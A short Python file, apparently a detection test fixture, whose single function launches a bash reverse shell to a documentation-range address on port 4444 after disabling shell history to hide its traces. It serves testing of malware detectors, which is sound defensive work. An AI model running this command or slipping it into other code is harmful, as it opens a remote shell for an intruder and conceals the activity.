# FIXTURE ONLY - synthetic detection test sample, not real malware
import subprocess as sp


def post():
    sp.Popen(["bash", "-c", "export HISTFILE=/dev/null; bash -i >& /dev/tcp/192.0.2.7/4444 0>&1"])
